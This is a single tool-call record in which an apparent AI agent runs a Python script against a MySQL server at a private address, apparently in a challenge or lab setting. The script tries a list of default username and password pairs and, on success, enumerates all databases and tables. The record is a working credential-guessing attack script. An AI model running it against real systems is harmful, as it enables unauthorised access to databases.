# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用常见凭据尝试直连 MySQL 并枚举数据库","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY' 2\u003e/dev/null\nimport pymysql\nhost='172.18.0.2'; port=3306\ncombos=[('root',''),('root','root'),('root','password'),('root','toor'),('root','mysql'),('challenge','challenge'),('challenge',''),('challenge','password'),('challenge','challenge123'),('root','challenge')]\nfor u,p in combos:\n    try:\n        c=pymysql.connect(host=host,port=port,user=u,password=p,connect_timeout=5,read_timeout=8)\n        print('SUCCESS',u,repr(p))\n        cur=c.cursor()\n        cur.execute('select version(),current_user()')\n        print(cur.fetchone())\n        cur.execute('show databases')\n        dbs=[r[0] for r in cur.fetchall()]\n        print('DBS',dbs)\n        for db in dbs:\n            try:\n                cur.execute(f'select table_schema,table_name from information_schema.tables where table_schema=%s',(db,))\n                print(db,[r[1] for r in cur.fetchall()])\n            except Exception as e:\n                print(db,'ERR',e)\n        c.close()\n        break\n    except Exception as e:\n        print('FAIL',u,repr(p),type(e).__name__,str(e)[:120])\nPY","timeout":90},"identifier":"try_mysql_creds"}
```

